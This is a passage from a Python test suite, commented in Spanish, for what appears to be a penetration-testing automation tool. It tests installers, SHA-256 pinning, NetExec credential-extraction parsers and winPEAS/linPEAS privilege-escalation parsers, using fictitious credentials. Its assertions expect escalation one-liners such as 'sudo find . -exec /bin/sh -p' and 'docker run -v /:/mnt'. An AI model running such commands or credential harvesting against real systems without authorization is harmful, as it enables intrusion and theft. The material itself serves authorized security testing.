            globals()["run_capture"] = lambda cmd, timeout=None, **kw: (1, "sudo: a password is required")
            ok7, err7 = _install_jsmith()
            assert ok7 is False and "password is required" in err7
        finally:
            globals()["_JSMITH_USERLISTS"] = _real_jsmith_urls
            globals()["is_root"] = _real_isroot
            globals()["run_capture"] = _real_rc_js
            _ur.urlopen = _real_urlopen

    # _install_awesome_mix1: comparte _install_system_wordlist con _install_jsmith (ya probado
    # arriba a fondo) — solo hace falta confirmar que usa SU PROPIO destino
    # (_AWESOME_MIX_USERLISTS[0], no el de jsmith.txt por un copy-paste) y su propia URL.
    _real_mix_urls = tuple(_AWESOME_MIX_USERLISTS)
    with _tf.TemporaryDirectory() as _md:
        _mdest = Path(_md) / "usr-share-sim" / "awesome-mix-vol1.txt"
        globals()["_AWESOME_MIX_USERLISTS"] = (str(_mdest),) + _real_mix_urls[1:]
        _ur.urlopen = lambda req, timeout=None: _FakeResp(b"john.smith\njsmith\njjs\n")
        try:
            globals()["is_root"] = lambda: True
            globals()["run_capture"] = _no_rc_expected   # rama root: no debe pasar por sudo
            ok8, err8 = _install_awesome_mix1()
            assert ok8 and err8 is None
            assert _mdest.read_bytes() == b"john.smith\njsmith\njjs\n"
        finally:
            globals()["_AWESOME_MIX_USERLISTS"] = _real_mix_urls
            globals()["is_root"] = _real_isroot
            globals()["run_capture"] = _real_rc_js
            _ur.urlopen = _real_urlopen

    # preflight(): con TOOL_PKGS/_FETCHABLE_RESOURCES de prueba (no se toca la red ni los
    # reales) — separa correctamente apt / descargable / puramente manual, y con
    # --install-missing SOLO descarga tras haber avisado (ya verificado arriba en la propia
    # construcción de 'missing': _tool_present se llama ANTES de ofrecer nada).
    _fake_args = argparse.Namespace(no_creds=True, default_creds=False, no_fuzz=True,
                                    no_searchsploit=True, no_footprint=False, nikto=False,
                                    cms_scan=False, crawl=False, nuclei=False,
                                    no_preflight=False, install_missing=True)
    _real_toolpkgs, _real_fetchable = globals()["TOOL_PKGS"], globals()["_FETCHABLE_RESOURCES"]
    _real_tool_present = globals()["_tool_present"]
    _pf_installed = {"fake-fetch-ok": False}

    def _fake_fetch_ok():
        _pf_installed["fake-fetch-ok"] = True
        return True, None

    def _fake_fetch_fail():
        return False, "motivo del fallo"

    def _fake_fetch_raises():
        raise RuntimeError("el fetcher petó")
    globals()["TOOL_PKGS"] = {
        "fake-fetch-ok":   (None, "recurso de prueba que SÍ se instala", ()),
        "fake-fetch-fail": (None, "recurso de prueba cuyo fetch falla (ok=False)", ()),
        "fake-fetch-boom": (None, "recurso de prueba cuyo fetch LANZA una excepción", ()),
        "fake-manual":     (None, "recurso de prueba sin fetcher (puramente manual)", ()),
    }
    globals()["_FETCHABLE_RESOURCES"] = {
        "fake-fetch-ok":   {"fetch": _fake_fetch_ok, "source": "fuente-ok"},
        "fake-fetch-fail": {"fetch": _fake_fetch_fail, "source": "fuente-fail"},
        "fake-fetch-boom": {"fetch": _fake_fetch_raises, "source": "fuente-boom"},
    }
    globals()["_tool_present"] = lambda t: _pf_installed.get(t, False)
    try:
        _pf_out = _io.StringIO()
        with _cl.redirect_stdout(_pf_out):
            _pf_ok = preflight(_fake_args, check_all=True, check_only=True)
        _pf_txt = _pf_out.getvalue()
        assert _pf_ok is True
        assert "fake-fetch-ok" in _pf_txt and "fuente-ok" in _pf_txt   # fuente SIEMPRE visible antes de tocar nada
        assert "Descargables automáticamente" in _pf_txt and "fake-manual" not in _pf_txt.split("Descargables")[1].split("\n")[0]
        assert "Requieren instalación manual" in _pf_txt and "fake-manual" in _pf_txt

        # --install-missing de verdad: descarga lo que tiene fetcher, deja el resto tal cual.
        _pf_out2 = _io.StringIO()
        with _cl.redirect_stdout(_pf_out2):
            preflight(_fake_args, check_all=True)
        _pf_txt2 = _pf_out2.getvalue()
        assert _pf_installed["fake-fetch-ok"] is True            # el fetcher que SÍ funciona, se llamó
        assert "fake-fetch-ok instalado correctamente" in _pf_txt2
        assert "No se pudo instalar fake-fetch-fail" in _pf_txt2 and "motivo del fallo" in _pf_txt2
        assert "No se pudo instalar fake-fetch-boom" in _pf_txt2 and "el fetcher petó" in _pf_txt2   # excepción atrapada, no tumba el resto
        assert "fake-manual" in _pf_txt2   # el puramente manual se sigue listando, nunca se intenta
    finally:
        globals()["TOOL_PKGS"], globals()["_FETCHABLE_RESOURCES"] = _real_toolpkgs, _real_fetchable
        globals()["_tool_present"] = _real_tool_present

    # _crtsh_bin / _kerbrute_bin deben encontrar un binario que _install_dest_bin dejó en
    # .local/bin — BUG REAL encontrado al revisar esto a fondo (pedido explícito del
    # usuario): _crtsh_bin() solo miraba en go/bin/opt-go-bin, así que una instalación
    # automática de crt.sh recién hecha (que SÍ deja el binario en .local/bin, ver
    # _install_dest_bin/_install_crtsh) no se detectaba a sí misma — _tool_present("crt.sh")
    # seguía dando False y preflight() avisaba "no se pudo instalar" aunque la descarga
    # SÍ había funcionado. kerbrute ya estaba bien (su _kerbrute_bin ya miraba en
    # .local/bin); el fix añadió ese mismo directorio a _crtsh_bin. Se simula un $HOME con
    # SUDO_UID (mismo camino que toma _bin_with_sudo_fallback bajo sudo) en vez de tocar el
    # HOME real.
    #
    # linux-exploit-suggester: MISMA familia de bug, pero un escalón más arriba —
    # _les_bin() SIEMPRE miró bien en .local/bin, el roto era _tool_present(), que caía al
    # `have(tool)` genérico con la key del dict ('linux-exploit-suggester', un nombre que el
    # binario real NUNCA usa: se instala como 'les.sh' o 'linux-exploit-suggester.sh') — así
    # que preflight lo daba por "instalación MANUAL" sin posibilidad de descarga aunque ya
    # estuviera instalado con uno de sus dos nombres válidos (pedido explícito del usuario,
    # al ver ese mensaje en un escaneo real). Se prueba junto a crt.sh/kerbrute.
    _real_rh, _real_have_fb = globals()["_real_home"], globals()["have"]
    _real_sudo_uid = os.environ.get("SUDO_UID")
    with tempfile.TemporaryDirectory() as _bd:
        _bindir = Path(_bd) / ".local" / "bin"
        _bindir.mkdir(parents=True)
        for _name in ("crt.sh", "kerbrute", "linux-exploit-suggester.sh"):
            _f = _bindir / _name
            _f.write_text("#!/bin/sh\n")
            _f.chmod(0o755)
        os.environ["SUDO_UID"] = "1000"
        globals()["_real_home"] = lambda ids: Path(_bd)
        globals()["have"] = lambda name: False   # nada en el PATH "real": fuerza a mirar home_dirs
        try:
            assert _crtsh_bin() == str(_bindir / "crt.sh")
            assert _kerbrute_bin() == str(_bindir / "kerbrute")
            assert _les_bin() == str(_bindir / "linux-exploit-suggester.sh")
            assert _tool_present("linux-exploit-suggester") is True   # el fix: ya no cae en have() a pelo
        finally:
            globals()["_real_home"], globals()["have"] = _real_rh, _real_have_fb
            if _real_sudo_uid is None:
                os.environ.pop("SUDO_UID", None)
            else:
                os.environ["SUDO_UID"] = _real_sudo_uid

    # _install_les: descarga directa de un único fichero (mismo patrón que _install_kerbrute,
    # sin tarball ni API de GitHub de por medio) — se mockea urlopen + _install_dest_bin, nunca
    # toca la red ni GitHub de verdad. Confirma que llega ejecutable y con el contenido exacto.
    _real_idb_les = globals()["_install_dest_bin"]
    with tempfile.TemporaryDirectory() as _ld:
        _ldest = Path(_ld) / "una-carpeta-que-no-existe-todavia" / "linux-exploit-suggester.sh"
        globals()["_install_dest_bin"] = lambda name: (_ldest, None)
        _les_bytes = b"#!/bin/bash\necho fake les\n"
        _real_pin_les = dict(_PINNED_DOWNLOADS["linux-exploit-suggester"])
        _PINNED_DOWNLOADS["linux-exploit-suggester"]["sha256"] = hashlib.sha256(_les_bytes).hexdigest()
        _ur.urlopen = lambda req, timeout=None: _FakeResp(_les_bytes)
        try:
            ok_les, err_les = _install_les()
            assert ok_les and err_les is None, err_les
            assert _ldest.is_file() and os.access(_ldest, os.X_OK)
            assert _ldest.read_bytes() == _les_bytes
            # v2.32.0: un script que no casa con el hash fijado NO se instala (ni se hace chmod +x).
            _ldest.unlink()
            _PINNED_DOWNLOADS["linux-exploit-suggester"]["sha256"] = "1" * 64
            ok_les2, err_les2 = _install_les()
            assert ok_les2 is False and "SHA-256 no coincide" in err_les2 and not _ldest.exists()
            # y kerbrute (binario suelto, mismo camino): bien con su hash, nada con otro.
            _kdest = Path(_ld) / "k" / "kerbrute"
            globals()["_install_dest_bin"] = lambda name: (_kdest, None)
            _kb = b"\x7fELF fake kerbrute"
            _real_pin_k = dict(_PINNED_DOWNLOADS["kerbrute"])
            _ur.urlopen = lambda req, timeout=None: _FakeResp(_kb)
            _PINNED_DOWNLOADS["kerbrute"]["sha256"] = hashlib.sha256(_kb).hexdigest()
            ok_k, err_k = _install_kerbrute()
            assert ok_k and os.access(_kdest, os.X_OK) and _kdest.read_bytes() == _kb, err_k
            _kdest.unlink()
            _PINNED_DOWNLOADS["kerbrute"]["sha256"] = "2" * 64
            ok_k2, err_k2 = _install_kerbrute()
            assert ok_k2 is False and not _kdest.exists(), err_k2
            _PINNED_DOWNLOADS["kerbrute"].update(_real_pin_k)
        finally:
            _PINNED_DOWNLOADS["linux-exploit-suggester"].update(_real_pin_les)
            globals()["_install_dest_bin"] = _real_idb_les
            _ur.urlopen = _real_urlopen

    # joomscan: BUG real encontrado en la misma revisión (pedido explícito del usuario:
    # "revisa si hay más herramientas que no den la opción de instalarlas") — TOOL_PKGS lo
    # marcaba (None, ...), como si no existiera paquete apt, pero Kali SÍ lo empaqueta tal
    # cual ('sudo apt install joomscan', confirmado contra la página oficial de Kali
    # Tools) — preflight lo daba por "instalación MANUAL" y nunca ofrecía instalarlo con
    # apt pese a que el paquete existe. No hay parser que probar aquí, solo fijar el dato.
    assert TOOL_PKGS["joomscan"][0] == "joomscan", TOOL_PKGS["joomscan"]

    # ── Tests de los nuevos parsers de módulos OSCP-safe (ninguna red, solo cadenas) ──────
    # _nxc_split_by_module + _nxc_payload_lines son la base; el resto llama a payload_lines.
    _mix_out = ("SMB         10.10.11.222    445    DC01             [*] Banner nxc\n"
                + _nxl("gpp_autologin", "[*] Searching SYSVOL") + "\n"
                + _nxl("gpp_autologin", "Usernames: ['AdminLocal']") + "\n"
                + _nxl("gpp_autologin", "Passwords: ['Winter2024!']") + "\n"
                + _nxl("reg-winlogon", "DefaultUserName: Operator") + "\n"
                + _nxl("reg-winlogon", "DefaultPassword: P@ssw0rd\x00") + "\n"   # REG_SZ con su NUL final, tal cual lo imprime el módulo
                + _nxl("runasppl", "RunAsPPL enabled") + "\n")
    _mods = ("gpp_autologin", "reg-winlogon", "runasppl")
    _per = _nxc_split_by_module(_mix_out, _mods)
    assert "Usernames:" in _per["gpp_autologin"] and "Passwords:" in _per["gpp_autologin"]
    assert "DefaultUserName" in _per["reg-winlogon"] and "RunAsPPL" not in _per["reg-winlogon"]   # no se cuela entre módulos
    assert "RunAsPPL enabled" in _per["runasppl"]
    # Las líneas con prefijo 'SMB' (banner) se descartan
    assert "Banner nxc" not in "\n".join(_per.values())

    # gpp_autologin: usernames y passwords extraídos del str-repr de lista
    _ga = _parse_gpp_autologin(_per["gpp_autologin"])
    assert _ga["usernames"] == ["AdminLocal"] and _ga["passwords"] == ["Winter2024!"]

    # reg-winlogon: DefaultUser/DefaultPassword extraídos como dict
    _rw = _parse_reg_winlogon(_per["reg-winlogon"])
    assert _rw["DefaultUserName"] == "Operator" and _rw["DefaultPassword"] == "P@ssw0rd"   # sin el NUL final (antes _pool_add la descartaba)

    # runasppl: enabled → True; disabled → False; sin línea → None
    assert _parse_runasppl(_per["runasppl"]) is True
    assert _parse_runasppl(_nxl("runasppl", "RunAsPPL disabled")) is False
    assert _parse_runasppl("") is None

    # eventlog_creds: cada acierto = 'Credentials found! <línea>' + Username:/Password: SOLO si su grupo
    # casó (eventlog_creds.py). Un acierto con solo contraseña (6+ car.) ya no desplaza los pares siguientes.
    _ev_out = "\n".join([
        _nxl("eventlog_creds", "Credentials found! C:\\tools\\app.exe -p Sup3rS3cret"),
        _nxl("eventlog_creds", "Password: Sup3rS3cret"),
        _nxl("eventlog_creds", "Credentials found! net use \\\\srv\\share /user:corp\\bob Summer24"),
        _nxl("eventlog_creds", "Username: corp\\bob"),
        _nxl("eventlog_creds", "Password: Summer24"),
        _nxl("eventlog_creds", "Credentials found! tool.exe -u onlyuser")])
    assert _parse_eventlog_creds(_ev_out) == [("corp\\bob", "Summer24")], _parse_eventlog_creds(_ev_out)

    # powershell_history: 'C:\<ruta> [ KW1 KW2 ]' por fichero con palabras sensibles; la ruta puede llevar
    # ESPACIOS (perfil 'John Doe'); las líneas del historial salen como '\t<línea>'.
    _ps_out = "\n".join([
        _nxl("powershell_history", "C:\\Users\\John Doe\\AppData\\Roaming\\Microsoft\\Windows\\PowerShell\\PSReadLine\\ConsoleHost_history.txt [ PASSW KEY ]"),
        _nxl("powershell_history", "\tInvoke-WebRequest -Uri http://x -Headers @{Authorization='Bearer xyz'}"),
        _nxl("powershell_history", "C:\\Users\\alice\\AppData\\Roaming\\Microsoft\\Windows\\PowerShell\\PSReadLine\\ConsoleHost_history.txt")])
    _ph = _parse_powershell_history(_ps_out)
    assert len(_ph) == 1 and _ph[0][0].startswith("C:\\Users\\John Doe\\") and set(_ph[0][1]) == {"PASSW", "KEY"}, _ph

    # winscp: parser multi-session con separadores '======='
    _wsc_out = "\n".join([_nxl("winscp", "=======prod-ftp======="), _nxl("winscp", "HostName: ftp.corp.local"),
                          _nxl("winscp", "UserName: svc_backup"), _nxl("winscp", "Password: Welcome1")])
    _ws = _parse_winscp(_wsc_out)
    assert _ws == [("prod-ftp", "ftp.corp.local", "svc_backup", "Welcome1")]

    # rdcman (v1.5.1): UNA línea por credencial '[winuser][perfil] servidor - user:pass' (o sin servidor);
    # empieza por '[' → antes _nxc_payload_lines la descartaba como banner.
    _rdc_out = "\n".join([
        _nxl("rdcman", "[alice][prod] srv-rdp.corp.local - CORP\\svc_rdp:P@ss:w0rd!"),
        _nxl("rdcman", "[alice][prod] srv-rdp.corp.local - CORP\\svc_rdp:P@ss:w0rd!"),   # repetida (dos bucles del módulo)
        _nxl("rdcman", "[alice][cred2] svc_other:Pw2")])
    assert _parse_rdcman(_rdc_out) == [("svc_rdp", "P@ss:w0rd!", "srv-rdp.corp.local"), ("svc_other", "Pw2", "")]
    assert _parse_rdcman(_nxl("rdcman", "Server: S")) == []   # el formato inventado de antes ya no casa

    # veeam (v1.5.1): TABLA 'Username Password Description' + separador + filas f"{u:<40} {p:<40} {d}"
    _veeam_out = "\n".join([
        _nxl("veeam", f"{'Username':<40} {'Password':<40} Description"),
        _nxl("veeam", f"{'--------':<40} {'--------':<40} -----------"),
        _nxl("veeam", f"{'svc_backup':<40} {'Welcome1':<40} Veeam service account"),
        _nxl("veeam", f"{'sa':<40} {'toor':<40} ")])
    assert _parse_veeam(_veeam_out) == [("svc_backup", "Welcome1", "Veeam service account"), ("sa", "toor", "")], _parse_veeam(_veeam_out)

    # mremoteng (v1.5.1): f"{name}:{host} - {domain}\\{username}:{password}"
    _mr_out = "\n".join([
        _nxl("mremoteng", "[*] Found confCons.xml file: Users\\alice\\AppData\\Roaming\\mRemoteNG\\confCons.xml"),
        _nxl("mremoteng", "Srv RDP: RDP://10.0.0.5:3389 - CORP\\admin:Pa:ss"),
        _nxl("mremoteng", "web01:  - web01\\bob:x y")])
    assert _parse_mremoteng(_mr_out) == [("admin", "Pa:ss", "10.0.0.5"), ("bob", "x y", "")], _parse_mremoteng(_mr_out)

    # putty (v1.5.1): bloque de clave privada vs bloque de credenciales de PROXY (no es una clave SSH)
    _pu_out = "\n".join([
        _nxl("putty", '[+] Private key found for user "alice", saved to /root/.nxc/modules/PuTTY/k.sec'),
        _nxl("putty", "Sessionname: s1"), _nxl("putty", "Host: h1:22"), _nxl("putty", "Protocol: ssh"),
        _nxl("putty", '[+] Found proxy credentials for user "alice"'),
        _nxl("putty", "Sessionname: s2"), _nxl("putty", "Host: h2:22"), _nxl("putty", "Protocol: ssh"),
        _nxl("putty", "Proxy Host: px:8080"), _nxl("putty", "Proxy Username: pu"), _nxl("putty", "Proxy Password: pp")])
    assert _parse_putty_sessions(_pu_out) == [("s1", "h1:22", "ssh")]
    assert _parse_putty_proxy(_pu_out) == [("s2", "px:8080", "pu", "pp")]

    # keepass_discover: procesos + ficheros
    _kp_out = "\n".join([_nxl("keepass_discover", 'Found process "KeePass.exe" with PID 1234 (user alice)'),
                         _nxl("keepass_discover", "Found C:\\Users\\alice\\Documents\\passwords.kdbx")])
    _kp = _parse_keepass_discover(_kp_out)
    assert _kp["processes"] == [("KeePass.exe", "1234", "alice")]
    assert _kp["files"] == ["C:\\Users\\alice\\Documents\\passwords.kdbx"]

    # bitlocker / uac / install_elevated / spooler / printnightmare / remove-mic / ntlmv1
    assert _parse_bitlocker(_nxl("bitlocker", "BitLocker is enabled on drive C: (Encryption Method: XTS_AES_256)") + "\n"
                            + _nxl("bitlocker", "BitLocker is disabled on drive D:")) == [("C:", True), ("D:", False)]
    assert _parse_uac(_nxl("uac", "UAC Status: 0 (UAC Disabled)")) is False
    assert _parse_uac(_nxl("uac", "UAC Status: 1 (UAC Enabled)")) is True
    assert _parse_install_elevated(_nxl("install_elevated", "AlwaysInstallElevated Status: 1 (Enabled)")) == 2
    assert _parse_install_elevated(_nxl("install_elevated", "AlwaysInstallElevated Status: 0 (Disabled)")) == 0
    assert _parse_spooler(_nxl("spooler", "Spooler service enabled")) is True
    assert _parse_printnightmare(_nxl("printnightmare", "Vulnerable, next step https://github.com/ly4k/PrintNightmare")) is True
    assert _parse_remove_mic(_nxl("remove-mic", "Potentially vulnerable to CVE-2019-1040, next step: ...")) is True
    # ntlmv1 (ntlmv1.py v1.5.1): SOLO imprime con nivel 0-2 → 'NTLMv1 allowed on: <host> - LmCompatibilityLevel = N'
    assert _parse_ntlmv1(_nxl("ntlmv1", "NTLMv1 allowed on: 10.10.11.222 - LmCompatibilityLevel = 2")) is True
    assert _parse_ntlmv1(_nxl("ntlmv1", "[*] algo")) is None and _parse_ntlmv1("") is None   # sin línea ≠ "no vulnerable"
    assert _parse_ntlmv1("NTLMv1 supported") is None   # el formato inventado de antes ya no casa

    # gpp_privileges (SMB, gpp_privileges.py v1.5.1): '[+] Privileges extracted from <ruta>:' + '<Priv>: a, b'
    _gpp_out = "\n".join([
        "SMB         10.10.11.222    445    DC01             [+] corp.local\\bob:Pw",
        _nxl("gpp_privileges", "[*] Searching for GptTmpl.inf files"),
        _nxl("gpp_privileges", "[+] Privileges extracted from corp.local/Policies/{31B2F340-016D-11D2-945F-00C04FB984F9}/MACHINE/Microsoft/Windows NT/SecEdit/GptTmpl.inf:"),
        _nxl("gpp_privileges", "SeDebugPrivilege: Administrators, svc_dbg"),
        _nxl("gpp_privileges", "SeNetworkLogonRight: Everyone, BUILTIN\\Remote Desktop Users")])
    _gper = _nxc_split_by_module(_gpp_out, ("gpp_privileges",))["gpp_privileges"]
    assert _parse_gpp_privileges(_gper) == [("SeDebugPrivilege", ["Administrators", "svc_dbg"]),
                                            ("SeNetworkLogonRight", ["Everyone", "BUILTIN\\Remote Desktop Users"])]
    _gres, _gseen = {"findings": []}, set()
    assert _gpp_priv_findings(_gres, "bob", _gper, _gseen) is True
    assert any(sv == "alta" and "SeDebugPrivilege" in t and t.startswith("SMB (cred bob)") for sv, t in _gres["findings"])
    assert any(sv == "info" and "SeNetworkLogonRight" in t for sv, t in _gres["findings"])
    assert _gpp_priv_findings(_gres, "bob", _gper, _gseen) is True and len(_gres["findings"]) == 2   # dedup por _add_once
    # y ya NO va en el lote LDAP (módulo SMB: nxc abortaría el lote entero)
    assert _nxc_bad_module(" Module GPP_PRIVILEGES is not supported for protocol ldap", ("dump-computers", "gpp_privileges")) == "gpp_privileges"

    # get-desc-users: SOLO las descripciones cuentan; la línea de login con 'Password' en la contraseña NO
    _gd_out = "\n".join([
        "LDAP        10.10.11.222    389    DC01             [+] corp.local\\bob:Password123!",
        _nxl("get-desc-users", "[+] Found following users: ", "389"),
        _nxl("get-desc-users", "User: Administrator description: Built-in account", "389"),
        _nxl("get-desc-users", "User: svc_backup description: Password: B4ckup2024!", "389")])
    assert _desc_users_hits(_gd_out) == [("svc_backup", "Password: B4ckup2024!")], _desc_users_hits(_gd_out)
    assert _desc_users_hits("LDAP 10.0.0.1 389 DC [+] corp.local\\bob:Password123!\n"
                            + _nxl("get-desc-users", "User: Administrator description: Built-in account", "389")) == []

    # ms17-010 / smbghost / webdav: 'no pudo comprobar' ≠ 'no vulnerable'
    assert _nxc_unchecked("ms17-010", _nxl("ms17-010", "[-] 10.10.11.222 Unable to detect if this host is vulnerable")) is not None
    assert _nxc_unchecked("ms17-010", _nxl("ms17-010", "[-] 10.10.11.222 does NOT appear vulnerable")) is None
    assert _nxc_unchecked("smbghost", _nxl("smbghost", "[-] Error while connecting to host: timed out")) is not None
    assert _nxc_unchecked("webdav", _nxl("webdav", "[-] Error enumerating WebDAV: STATUS_ACCESS_DENIED")) is not None
    assert _nxc_unchecked("webdav", _nxl("webdav", "WebClient Service enabled on: 10.10.11.222")) is None
    _ur = {"findings": []}
    assert _unchecked_finding(_ur, "webdav", _nxl("webdav", "[-] Error enumerating WebDAV: STATUS_ACCESS_DENIED")) is True
    assert _ur["findings"][0][0] == "info" and "NO CONCLUYENTE" in _ur["findings"][0][1]
    assert _unchecked_finding(_ur, "webdav", "") is False

    # daclread: 'SID not found' = no leyó ninguna DACL (no es 'sin derechos')
    assert _daclread_unresolved(_nxl("daclread", "[-] Principal SID not found in LDAP (bob@corp.local)", "389")) == ["Principal SID not found in LDAP (bob@corp.local)"]
    assert _daclread_unresolved(_nxl("daclread", "[-] Target SID not found in LDAP (Domain Admins)", "389")) == ["Target SID not found in LDAP (Domain Admins)"]
    assert _daclread_unresolved(_nxl("daclread", "ACE[0] info", "389")) == []

    # ── Privesc Windows offline (--winpeas): distila señales de formato ESTABLE (la tabla de
    # 'whoami /priv', el valor de registro AlwaysInstallElevated, la ruta de imagen del servicio),
    # NO la prosa/color de winPEAS (que varía por versión) — mismo principio anti-ruido del resto.
    _wp_privtab = ("Privilege Name                Description            State\n"
                   "============================= ====================== ========\n"
                   "\x1b[1;31mSeImpersonatePrivilege\x1b[0m        Impersonate a client   Enabled\n"
                   "SeChangeNotifyPrivilege       Bypass traverse        Enabled\n"
                   "SeShutdownPrivilege           Shut down the system   Disabled\n")
    _wp = _parse_win_privs(_wp_privtab)
    assert _wp.get("SeImpersonatePrivilege") is True and _wp.get("SeShutdownPrivilege") is False   # estado de la tabla, pese al color ANSI
    _wp_bare = _parse_win_privs("Token's privileges:\n    SeDebugPrivilege\n    SeBackupPrivilege\n")
    assert _wp_bare.get("SeDebugPrivilege") is True and _wp_bare.get("SeBackupPrivilege") is True   # nombre suelto (token-held) → habilitado
    _aie_both = ("HKEY_LOCAL_MACHINE\\Software\\Policies\\Microsoft\\Windows\\Installer\n"
                 "    AlwaysInstallElevated    REG_DWORD    0x1\n"
                 "HKEY_CURRENT_USER\\Software\\Policies\\Microsoft\\Windows\\Installer\n"
                 "    AlwaysInstallElevated    REG_DWORD    0x1\n")
    assert _parse_always_install_elevated_dump(_aie_both) == {"HKLM", "HKCU"}
    assert _parse_always_install_elevated_dump("HKLM\\...\\Installer\n    AlwaysInstallElevated REG_DWORD 0x1\n") == {"HKLM"}   # una sola rama
    assert _parse_always_install_elevated_dump("HKLM ... AlwaysInstallElevated REG_DWORD 0x0\n") == set()   # =0 → no explotable
    assert _unquoted_hijack_points(r"C:\Program Files\Some Dir\svc.exe") == [r"C:\Program.exe", r"C:\Program Files\Some.exe"]
    _unq = _unquoted_service_hijacks('BINARY_PATH_NAME : C:\\Program Files\\Some Dir\\svc.exe\n'
                                     'BINARY_PATH_NAME : "C:\\Program Files\\Good\\q.exe"\n'
                                     'BINARY_PATH_NAME : C:\\Windows\\System32\\safe.exe\n')
    assert len(_unq) == 1 and _unq[0][0] == r"C:\Program Files\Some Dir\svc.exe"   # ignora la entrecomillada (segura) y la de C:\Windows
    _wp_res = _winpeas_findings(_wp_privtab + _aie_both + "BINARY_PATH_NAME : C:\\Program Files\\Some Dir\\svc.exe\n")
    _wp_next = " ".join(_wp_res["next"])
    assert any(s == "critica" and "SeImpersonatePrivilege" in t for s, t in _wp_res["findings"]) and "PrintSpoofer" in _wp_next
    assert any(s == "critica" and "AlwaysInstallElevated" in t for s, t in _wp_res["findings"]) and "msiexec" in _wp_next
    assert any(s == "alta" and "SIN comillas" in t for s, t in _wp_res["findings"])
    # 2.21.1: el icacls de la RAÍZ debe mirar 'C:\' (no 'C:', que en Windows apunta al dir ACTUAL de C:)
    assert 'icacls "C:\\"' in _wp_next and 'icacls "C:\\Program Files"' in _wp_next, _wp_next
    assert 'icacls "C:"' not in _wp_next   # el bug: nunca el dir actual
    _wp_empty = _winpeas_findings("texto sin nada reconocible\nSeShutdownPrivilege  Shut down  Disabled\n")
    assert len(_wp_empty["findings"]) == 1 and _wp_empty["findings"][0][0] == "info"   # sin vectores de formato estable → un único info

    # ── Privesc Linux offline (--linpeas): reutiliza los parsers del enum por SSH sobre señales de
    # formato ESTABLE (sudo -l, 'id', getcap, 'ls -l' de SUID), no las cabeceras coloreadas de linPEAS.
    assert _linpeas_suid_paths("-rwsr-xr-x 1 root root 16000 Jan 1 2020 /usr/bin/find\n"
                               "-rw-r--r-- 1 root root 10 Jan 1 2020 /etc/passwd\n") == ["/usr/bin/find"]   # solo el del bit SUID
    _lp = _linpeas_findings("User may run the following commands:\n"
                            "    (root) NOPASSWD: /usr/bin/find\n"
                            "uid=1000(bob) gid=1000(bob) groups=1000(bob),998(docker)\n"
                            "/usr/bin/python3.11 = cap_setuid+ep\n"
                            "-rwsr-xr-x 1 root root 16000 Jan 1 2020 /usr/bin/find\n")
    _lp_next = " ".join(_lp["next"])
    assert any(s == "alta" and "sudo NOPASSWD" in t and "find" in t for s, t in _lp["findings"]) and "sudo find . -exec /bin/sh -p" in _lp_next
    assert any(s == "critica" and "docker" in t for s, t in _lp["findings"]) and "docker run -v /:/mnt" in _lp_next
    assert any(s == "alta" and "capability" in t and "python3.11" in t for s, t in _lp["findings"])
    assert any(s == "alta" and "SUID" in t and "find" in t for s, t in _lp["findings"])
    assert any(s == "critica" and "NOPASSWD: ALL" in t for s, t in _linpeas_findings("    (ALL : ALL) NOPASSWD: ALL\n")["findings"])
    _lp_none = _linpeas_findings("solo texto de linpeas sin nada reconocible\n")
    assert len(_lp_none["findings"]) == 1 and _lp_none["findings"][0][0] == "info"   # sin vectores → un único info

    # ── --winpeas sobre un volcado REAL de winPEASexe (formatos confirmados en su código, ver los
    # comentarios de cada parser). Antes un volcado así salía casi vacío: ni los privilegios
    # ('SePriv: SE_PRIVILEGE_ENABLED'), ni AlwaysInstallElevated (frase propia de winPEAS), ni las
    # debilidades de servicio que el propio winPEAS marca se reconocían — y en cambio cualquier
    # proceso bajo 'C:\Program Files\…' se reportaba como "servicio sin comillas".
    _wpe = "\n".join([
        "╔══════════╣ Current process token privileges (T1134.001)",
        "    SeImpersonatePrivilege: SE_PRIVILEGE_ENABLED_BY_DEFAULT, SE_PRIVILEGE_ENABLED",
        "    SeBackupPrivilege: DISABLED",
        "    SeChangeNotifyPrivilege: SE_PRIVILEGE_ENABLED_BY_DEFAULT, SE_PRIVILEGE_ENABLED",
        "╔══════════╣ Checking AlwaysInstallElevated (T1548.002)",
        "    HKLM policy value: 1",
        "    HKCU policy value: 1",
        "╔══════════╣ Looking for AutoLogon credentials (T1552.002)",
        "    DefaultDomainName             :  CORP",
        "    DefaultUserName               :  svc_kiosk",
        "    DefaultPassword               :  K10sk!2024",
        "╔══════════╣ Interesting Services -non Microsoft- (T1007)",
        "    VulnSvc(Acme - Vuln Service)[C:\\Program Files\\Acme Tools\\svc.exe] - Auto - Running - No quotes and Space detected",
        "    YOU CAN MODIFY THIS SERVICE: AllAccess",
        "    File Permissions: Users [AllAccess]",
        "    Possible DLL Hijacking in binary folder: C:\\Program Files\\Acme Tools (Users [AllAccess])",
        "   =================================================================================================",
        "    OkSvc(Acme - Fine)[\"C:\\Program Files\\Acme Tools\\ok.exe\"] - Auto - Running",
        "╔══════════╣ Modifiable Services (T1543.003)",
        "    LOOKS LIKE YOU CAN MODIFY OR START/STOP SOME SERVICE/s:",
        "    OtherSvc: AllAccess",
        "    StartOnly: Start",
        "",
        "╔══════════╣ Checking write permissions in PATH folders (DLL Hijacking) (T1574.001)",
        "    (DLL Hijacking) C:\\Tools\\bin: Authenticated Users [WriteData/CreateFiles]",
        "╔══════════╣ Running processes",
        "    vmtoolsd(1234)[C:\\Program Files\\VMware\\VMware Tools\\vmtoolsd.exe] -- POwn: SYSTEM",
        ""])
    _wpe_privs = _parse_win_privs(_wpe)
    assert _wpe_privs == {"SeImpersonatePrivilege": True, "SeBackupPrivilege": False, "SeChangeNotifyPrivilege": True}, _wpe_privs
    assert _parse_always_install_elevated_dump(_wpe) == {"HKLM", "HKCU"}
    # Redacción de winPEAS hasta principios de 2026 + cabecera '[+]' antigua.
    assert _parse_always_install_elevated_dump("  [+] Checking AlwaysInstallElevated\n    AlwaysInstallElevated set to 1 in HKLM!\n"
                                               "    AlwaysInstallElevated set to 1 in HKCU!\n") == {"HKLM", "HKCU"}
    assert _parse_always_install_elevated_dump("    HKLM policy value: 1\n    HKCU policy value: missing\n") == {"HKLM"}
    assert _parse_always_install_elevated_dump("    HKLM policy value: 0\n    HKCU policy value: 0\n") == set()
    _wsf = _winpeas_service_flags(_wpe)
    assert [x["name"] for x in _wsf["services"]] == ["VulnSvc", "OtherSvc"], _wsf   # OkSvc/StartOnly/vmtoolsd fuera
    assert _wsf["services"][0] == {"name": "VulnSvc", "path": "C:\\Program Files\\Acme Tools\\svc.exe", "unquoted": True,
                                   "modify": "AllAccess", "file": "Users [AllAccess]",
